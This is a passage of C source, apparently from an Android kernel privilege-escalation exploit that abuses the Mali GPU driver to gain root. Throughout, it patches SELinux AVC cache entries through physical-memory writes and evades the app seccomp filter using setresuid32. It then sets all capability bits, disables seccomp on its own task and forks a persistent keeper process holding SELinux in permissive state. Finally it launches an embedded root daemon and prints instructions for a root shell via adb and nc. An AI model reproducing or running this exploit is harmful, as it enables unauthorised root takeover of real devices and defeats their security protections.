                        int w2 = phys_write_fast(nphys + 0x1c, &nfl, 4);
                        if (w2 == 0) patched_nodes++;
                        if (verify_flag < 0) {
                            uint64_t back = 0;
                            phys_read_safe(nphys + 0x1c, &back);
                            verify_flag = ((uint32_t)back == nfl) ? 1 : 0;
                            printf("[*] a%d: first AVC patch nphys=%llx ssid=%u tsid=%u tclass=%u fl %x->%x verify=%d\n",
                                   a, (unsigned long long)nphys, ssid, tsid, tclass,
                                   fl, nfl, verify_flag);
                        }
                        if ((nxt_list & 7) != 0 || nxt_list == cur_list) break;
                        cur_list = nxt_list;
                    }
                }
                printf("[*] a%d: AVC cache walked: nonempty slots=%d nodes patched=%d skipped=%d verify=%d\n",
                       a, slots_nonempty, patched_nodes, skipped, verify_flag);
        log_sync();
                fast_invalidate();
            }

            /* HKIP: do not write uid=0 directly.  Give only CAP_SETUID|CAP_SETGID
             * in cap_effective (CRED_CAPS_OFF+2*8 = 0x38), then do a legitimate
             * setgid(0)/setuid(0): commit_creds lets HKIP set the per-PID root
             * bit via HVC (same technique as ghostlock-play3). */
            uint64_t eff = 0xc0ull;
            map_write(cred_phys + 0x38ull, &eff, 8);
            if (real_phys != cred_phys)
                map_write(real_phys + 0x38ull, &eff, 8);
            uint64_t eff_chk = 0;
            map_read(cred_phys + 0x38ull, &eff_chk, 8);
            printf("[*] a%d: cap_effective now=%llx (want c0)\n", a,
                   (unsigned long long)eff_chk);
                log_sync();
            errno = 0;
            /* Android zygote app seccomp traps setuid(23/213) and setgid(214),
             * but leaves setresuid32(208) unfiltered. setresuid32(0,0,0) calls
             * commit_creds -> hkip_update_xid_root (sets HKIP root bits via HVC)
             * exactly like setuid(0) on a shell context. */
            int rg = 0, eg = 0;
            errno = 0;
            int ru = (int)syscall(208, 0UL, 0UL, 0UL);
            int eu = errno;
            printf("[*] a%d: setresuid32=%d(e=%d) getuid=%d getgid=%d\n",
                   a, ru, eu, getuid(), getgid());
        log_sync();
            if (getuid() == 0) {
                uint64_t c2 = 0;
                map_read(task_phys + 0x7e8ull, &c2, 8);
                uint64_t cp2 = c2 - (0xffffffc000000000ull - ms);
                unsigned char ones[8];
                memset(ones, 0xff, sizeof ones);
                map_write(cp2 + 0x28ull, ones, 8); /* cap_inheritable */
                map_write(cp2 + 0x30ull, ones, 8); /* cap_permitted */
                map_write(cp2 + 0x38ull, ones, 8); /* cap_effective */
                map_write(cp2 + 0x40ull, ones, 8); /* cap_bset */
                map_write(cp2 + 0x48ull, ones, 8); /* cap_ambient */
                printf("[+] a%d: ROOT uid=%d gid=%d\n", a, getuid(), getgid());

                /* Disable seccomp on our own task BEFORE launching ionx-core so
                 * the daemon and all its child shells run with Seccomp: 0.
                 * Mandatory order: clear TIF_SECCOMP (thread flags bit 11) FIRST,
                 * then seccomp.mode=0 (otherwise __secure_computing hits BUG()).
                 * task+0 = thread_info.flags, task+0x890 = seccomp.mode (verified
                 * via __secure_computing.cfi disassembly). */
                {
                    uint64_t tf = 0;
                    uint32_t sm = 0;
                    map_read(task_phys + 0x0ull, &tf, 8);
                    map_read(task_phys + 0x890ull, &sm, 4);
                    uint64_t ntf = tf & ~(1ULL << 11);
                    int w1 = map_write(task_phys + 0x0ull, &ntf, 8);
                    uint32_t z = 0;
                    int w2 = map_write(task_phys + 0x890ull, &z, 4);
                    long pr = prctl(PR_GET_SECCOMP, 0, 0, 0, 0);
                    printf("[*] seccomp clear: flags=%llx mode_before=%u w1=%d w2=%d PR_GET_SECCOMP=%ld\n",
                           (unsigned long long)tf, sm, w1, w2, pr);
                    log_sync();
                }

                /* Keep the GPU kctx (and thus the drain region's physical pages,
                 * including scratch_va that holds permissive_map's ebitmap) alive
                 * forever WITHOUT relying on /proc/self/pagemap or mlock+pagemap.
                 * A dedicated keeper process forked here never execs and keeps
                 * mali_fd open; its private kernel mm and fd table hold the kctx
                 * reference independently of this main process. */
                printf("[*] forking GPU kctx keeper process...\n");
                fflush(NULL);
                pid_t keeper = fork();
                if (keeper == 0) {
                    setsid();
                    prctl(PR_SET_NAME, "gpu-root-keeper", 0, 0, 0);
                    signal(SIGHUP, SIG_IGN);
                    signal(SIGTERM, SIG_IGN);
                    signal(SIGINT, SIG_IGN);
                    signal(SIGPIPE, SIG_IGN);
                    for (int fd = 3; fd < 1024; fd++) {
                        if (fd != mali_fd) close(fd);
                    }
                    int nf = open("/dev/null", O_RDWR | O_CLOEXEC);
                    if (nf >= 0) {
                        if (nf != 0) dup2(nf, 0);
                        if (nf != 1) dup2(nf, 1);
                        if (nf != 2) dup2(nf, 2);
                        if (nf > 2) close(nf);
                    }
                    for (;;) pause();
                    _exit(0);
                }

                /* Clean up exploit window state in this process. Keeper keeps
                 * its own independent reference to mali_fd/kctx alive. */
                wipe_entries();
                log_sync();
                if (cin) { fclose(cin); cin = NULL; }
                if (cout) { fclose(cout); cout = NULL; }
                cpid = 0;
                for (int ci = 0; ci < ncmaps; ci++)
                    if (cmaps[ci]) munmap(cmaps[ci], cmap_lens[ci]);
                if (mali_fd >= 0) { keep_fd_alive(mali_fd); close(mali_fd); mali_fd = -1; }

                int ionx_ok = launch_embedded_ionx();
                printf("[***] GPU root chain finished: uid=%d gid=%d, keeper pid=%d, ionx-core ready=%d\n",
                       getuid(), getgid(), (int)keeper, ionx_ok);
                printf("[***] In Termux you can now run: sudo id   or   ~/ionx -c 'id'\n");
                printf("[***] Do NOT kill 'gpu-root-keeper' (holds SELinux permissive memory). Reboot resets cleanly.\n");
                printf("[run] full log saved to: %s\n", g_log_path);
                fflush(stdout);
                return ionx_ok ? 0 : 2;
            }
            printf("[-] a%d: setuid path failed\n", a);
                log_sync();
            goto next;
        }

next:
        wipe_entries();   /* while the stale mapping is still alive */
        for (int ci = 0; ci < ncmaps; ci++) {
            if (cmaps[ci])
                munmap(cmaps[ci], cmap_lens[ci]);
            cmaps[ci] = NULL;
        }
        ncmaps = 0;
        if (desc_cpu) {
            munmap(desc_cpu, 512 * 0x1000);
            desc_cpu = NULL;
        }
        if (jobbuf) {
            munmap(jobbuf, 0x1000);
            jobbuf = NULL;
        }
        if (scratch) {
            munmap(scratch, 0x1000);
            scratch = NULL;
        }
        if (map_track) {
            munmap(map_track, 0x1000);
            map_track = NULL;
        }
        if (mali_fd >= 0) {
            keep_fd_alive(mali_fd);
            close(mali_fd);
            mali_fd = -1;
        }
    }

    if (!got_alias) {
        printf("[-] no root after %d attempts\n", attempts);
        printf("[run] full log saved to: %s\n", g_log_path);
        log_sync();
        if (cin) fclose(cin);
        if (cout) fclose(cout);
        return 1;
    }

    printf("[***] success — cleaning up window state\n");
    wipe_entries();   /* make all teardown safe */
    fprintf(cin, "Q\n");
    printf("[***] connect: adb forward tcp:4322 tcp:4322 && nc 127.0.0.1 4322\n");
    return 0;
}
